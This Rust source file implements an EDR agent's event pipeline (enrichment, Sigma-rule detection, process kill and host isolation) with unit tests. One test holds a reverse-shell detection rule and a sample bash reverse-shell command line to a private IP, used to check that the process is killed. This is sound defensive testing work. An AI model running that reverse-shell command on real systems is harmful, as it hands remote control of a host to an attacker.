//! The event pipeline thread: enrich -> exclusions -> detect -> respond ->
//! queue. Single-threaded by design (the process table needs arrival order);
//! rule and policy updates arrive on a control channel.

use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use crossbeam_channel::{select, Receiver};

use crate::detect::{DetectionContent, Detector};
use crate::event::{Activity, Event, EventClass};
use crate::policy::{Mode, Policy};
use crate::proctable::{ProcTableConfig, ProcessTable};
use crate::queue::DiskQueue;
use crate::response::{response_event, ResponseExecutor};

#[derive(Debug, Clone, Default)]
pub struct HostInfo {
    pub agent_id: String,
    pub hostname: String,
    pub os: String,
}

pub enum Control {
    Content(Arc<DetectionContent>),
    Policy(Policy),
}

#[derive(Debug, Default)]
pub struct PipelineStats {
    pub events_in: AtomicU64,
    pub findings: AtomicU64,
    pub responses: AtomicU64,
    pub queue_errors: AtomicU64,
    /// Latest `agent_status.mode` seen from the sensor (heartbeat field).
    pub sensor_mode: Mutex<String>,
}

impl PipelineStats {
    pub fn sensor_mode(&self) -> String {
        self.sensor_mode.lock().map(|m| m.clone()).unwrap_or_default()
    }
}

pub struct Pipeline {
    host: HostInfo,
    table: ProcessTable,
    detector: Detector,
    executor: Arc<ResponseExecutor>,
    policy: Policy,
    self_pid: u32,
    /// Always kept reachable when isolating (the server endpoint).
    isolation_extra_allow: Vec<String>,
    pub stats: Arc<PipelineStats>,
}

impl Pipeline {
    pub fn new(host: HostInfo, policy: Policy, content: Arc<DetectionContent>, executor: Arc<ResponseExecutor>) -> Self {
        let cfg = ProcTableConfig { script_capture: policy.script_capture, excerpt_bytes: policy.excerpt_bytes, ..Default::default() };
        Pipeline {
            table: ProcessTable::new(&host.agent_id, cfg),
            host,
            detector: Detector::new(content),
            executor,
            policy,
            self_pid: std::process::id(),
            isolation_extra_allow: Vec::new(),
            stats: Arc::new(PipelineStats::default()),
        }
    }

    pub fn set_policy(&mut self, p: Policy) {
        self.table.set_script_capture(p.script_capture, p.excerpt_bytes);
        self.policy = p;
    }

    /// Endpoints that must stay reachable when a sensor requests isolation.
    pub fn set_isolation_extra_allow(&mut self, allow: Vec<String>) {
        self.isolation_extra_allow = allow;
    }

    pub fn set_content(&mut self, c: Arc<DetectionContent>) {
        self.detector.swap(c);
    }

    /// Replay mode (test harness): do not hash local files for events
    /// recorded elsewhere.
    pub fn set_offline(&mut self) {
        self.table.set_hash_executables(false);
    }

    pub fn table(&self) -> &ProcessTable {
        &self.table
    }

    /// Process one raw event; returns everything to ship (the event first,
    /// then findings and response actions).
    pub fn process(&mut self, mut ev: Event) -> Vec<Event> {
        self.stats.events_in.fetch_add(1, Ordering::Relaxed);
        ev.stamp_host(&self.host.agent_id, &self.host.hostname, &self.host.os);
        // Never report on ourselves (avoids feedback loops from our own I/O).
        // Helper processes the agent starts itself (codesign, mdfind, nft, netsh, ...)
        // are dropped too: their parent is the agent.
        let own_helper = ev.process.as_ref().is_some_and(|p| p.ppid == self.self_pid && p.pid != 0);
        if (ev.pid() == Some(self.self_pid) || own_helper)
            && !matches!(ev.class, EventClass::DetectionFinding | EventClass::ResponseAction)
        {
            return Vec::new();
        }
        self.table.enrich(&mut ev);
        let mut out = Vec::new();
        if let Some(st) = &ev.agent_status {
            if !st.mode.is_empty() {
                if let Ok(mut m) = self.stats.sensor_mode.lock() {
                    *m = st.mode.clone();
                }
            }
        }
        if let Some(r) = self.sensor_isolation_request(&ev) {
            self.stats.responses.fetch_add(1, Ordering::Relaxed);
            out.push(r);
        }
        if !self.policy.exclusions.event_excluded(&ev) {
            for det in self.detector.evaluate(&ev) {
                self.stats.findings.fetch_add(1, Ordering::Relaxed);
                let resp = self.executor.on_detection(&det, &ev, &self.policy);
                out.push(det.finding);
                if let Some(r) = resp {
                    self.stats.responses.fetch_add(1, Ordering::Relaxed);
                    out.push(r);
                }
            }
        }
        out.insert(0, ev);
        out
    }

    /// A sensor (e.g. the macOS ransomware decoy watcher) may emit
    /// `response_action` / `isolate_host` with status `pending` to *request*
    /// host isolation. Honour it only in prevent mode, with the policy
    /// allow-list plus the server endpoint; the executor persists the state
    /// so isolation is re-applied after a restart.
    fn sensor_isolation_request(&self, ev: &Event) -> Option<Event> {
        if ev.class != EventClass::ResponseAction {
            return None;
        }
        let r = ev.response.as_ref()?;
        if !matches!(r.action.as_str(), "isolate_host" | "isolate") || r.status != "pending" {
            return None;
        }
        if self.policy.mode != Mode::Prevent || self.executor.is_isolated() {
            return None;
        }
        let mut allow = self.policy.isolation_allowlist.clone();
        for a in &self.isolation_extra_allow {
            if !a.is_empty() && !allow.contains(a) {
                allow.push(a.clone());
            }
        }
        let mut info = self.executor.isolate(&allow);
        info.reason = if info.reason.is_empty() { format!("sensor request: {}", r.reason) } else { format!("sensor request: {}; {}", r.reason, info.reason) };
        Some(response_event(ev, ev.severity.max(3), Activity::Isolate, info))
    }

    /// Run until `stop` is set or the event channel closes.
    pub fn run(mut self, events: Receiver<Event>, control: Receiver<Control>, queue: Arc<DiskQueue>, stop: Arc<AtomicBool>) {
        let tick = crossbeam_channel::tick(Duration::from_secs(1));
        while !stop.load(Ordering::Relaxed) {
            select! {
                recv(events) -> msg => match msg {
                    Ok(ev) => {
                        for e in self.process(ev) {
                            if let Err(err) = queue.push(&e.to_ndjson_line()) {
                                // Log the first failure and then every 1000th (is_multiple_of needs Rust 1.87; MSRV is 1.82).
                                #[allow(clippy::manual_is_multiple_of)]
                                let log_it = self.stats.queue_errors.fetch_add(1, Ordering::Relaxed) % 1000 == 0;
                                if log_it {
                                    log::error!("queue push failed: {err:#}");
                                }
                            }
                        }
                    }
                    Err(_) => break,
                },
                recv(control) -> msg => match msg {
                    Ok(Control::Content(c)) => {
                        log::info!("detection content {} active ({} rules, {} IOCs)", c.version, c.rules.len(), c.ioc.len());
                        self.set_content(c);
                    }
                    Ok(Control::Policy(p)) => {
                        log::info!("policy {} active (mode {:?})", p.version_string(), p.mode);
                        queue.set_max_bytes(p.max_queue_mb.saturating_mul(1024 * 1024));
                        self.set_policy(p);
                    }
                    Err(_) => {}
                },
                recv(tick) -> _ => queue.flush(),
            }
        }
        queue.flush();
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::{Activity, Process};
    use crate::policy::Mode;
    use crate::response::tests::Recorder;
    use crate::sigma::RuleSet;

    #[test]
    fn end_to_end_detect_and_prevent() {
        let yaml = "title: rev shell\nid: rs\nlevel: critical\nlogsource: {category: process_creation, product: linux}\ndetection:\n  s:\n    CommandLine|contains: '/dev/tcp/'\n  condition: s\nresponse: {action: kill_process, min_mode: prevent}\n";
        let (rules, _) = RuleSet::compile(vec![("x".to_string(), yaml)]);
        let content = Arc::new(DetectionContent { version: "1".into(), rules, ..Default::default() });
        let rec = Arc::new(Recorder::default());
        let ex = Arc::new(ResponseExecutor::new(rec.clone(), std::env::temp_dir()));
        let host = HostInfo { agent_id: "a1".into(), hostname: "h".into(), os: "linux".into() };
        let policy = Policy { mode: Mode::Prevent, ..Policy::default() };
        let mut p = Pipeline::new(host, policy, content, ex);
        let mut ev = Event::new(EventClass::ProcessActivity, Activity::Launch);
        ev.process = Some(Process { pid: 777, ppid: 1, path: "/bin/bash".into(), cmd_line: "bash -i >& /dev/tcp/10.0.0.1/9 0>&1".into(), start_ns: 5, ..Default::default() });
        let out = p.process(ev);
        assert_eq!(out.len(), 3, "{out:#?}");
        assert_eq!(out[0].agent_id, "a1");
        assert_eq!(out[0].process.as_ref().unwrap().uid.len(), 32);
        assert_eq!(out[1].class, EventClass::DetectionFinding);
        assert_eq!(out[2].class, EventClass::ResponseAction);
        assert_eq!(*rec.killed.lock().unwrap(), vec![777]);
    }

    fn isolate_request() -> Event {
        let mut ev = Event::new(EventClass::ResponseAction, Activity::Isolate);
        ev.severity = 3;
        ev.response = Some(crate::event::ResponseInfo { action: "isolate_host".into(), target: "host".into(), status: "pending".into(), reason: "decoy touched".into() });
        ev
    }

    #[test]
    fn sensor_isolation_request_honoured_only_in_prevent() {
        let dir = std::env::temp_dir().join(format!("edr-iso-{}", crate::util::new_id()));
        std::fs::create_dir_all(&dir).unwrap();
        let state = dir.join("isolation.json");
        let rec = Arc::new(Recorder::default());
        let ex = Arc::new(ResponseExecutor::new(rec.clone(), dir.clone()).with_isolation_state(state.clone()));
        let host = HostInfo { agent_id: "a1".into(), hostname: "h".into(), os: "macos".into() };
        let content = Arc::new(DetectionContent::default());

        // Detect mode: passes through, no isolation.
        let mut p = Pipeline::new(host.clone(), Policy::default(), content.clone(), ex.clone());
        let out = p.process(isolate_request());
        assert_eq!(out.len(), 1);
        assert!(rec.isolated.lock().unwrap().is_empty());

        // Prevent mode: isolates with policy allow-list + server endpoint, persists state.
        let policy = Policy { mode: Mode::Prevent, isolation_allowlist: vec!["10.0.0.5:443".into()], ..Policy::default() };
        let mut p = Pipeline::new(host, policy, content, ex);
        p.set_isolation_extra_allow(vec!["edr.example:8443".into()]);
        let out = p.process(isolate_request());
        assert_eq!(out.len(), 2, "{out:#?}");
        assert_eq!(out[1].response.as_ref().unwrap().status, "success");
        assert_eq!(*rec.isolated.lock().unwrap(), vec![vec!["10.0.0.5:443".to_string(), "edr.example:8443".to_string()]]);
        assert!(state.exists());
        // Already isolated: a second request is not re-applied.
        assert_eq!(p.process(isolate_request()).len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn agent_status_updates_sensor_mode() {
        let rec = Arc::new(Recorder::default());
        let ex = Arc::new(ResponseExecutor::new(rec, std::env::temp_dir()));
        let mut p = Pipeline::new(HostInfo::default(), Policy::default(), Arc::new(DetectionContent::default()), ex);
        let mut ev = Event::new(EventClass::DetectionFinding, Activity::Execute);
        ev.agent_status = Some(crate::event::AgentStatus { mode: "standard".into(), reason: "not entitled".into() });
        p.process(ev);
        assert_eq!(p.stats.sensor_mode(), "standard");
    }

    #[test]
    fn own_helper_processes_are_dropped() {
        let rec = Arc::new(Recorder::default());
        let ex = Arc::new(ResponseExecutor::new(rec, std::env::temp_dir()));
        let mut p = Pipeline::new(HostInfo::default(), Policy::default(), Arc::new(DetectionContent::default()), ex);
        let mut helper = Event::new(EventClass::ProcessActivity, Activity::Launch);
        helper.process = Some(Process { pid: 4242, ppid: std::process::id(), path: "/usr/bin/codesign".into(), start_ns: 1, ..Default::default() });
        assert!(p.process(helper).is_empty());
        let mut other = Event::new(EventClass::ProcessActivity, Activity::Launch);
        other.process = Some(Process { pid: 4243, ppid: 1, path: "/bin/ls".into(), start_ns: 2, ..Default::default() });
        assert_eq!(p.process(other).len(), 1);
    }
}
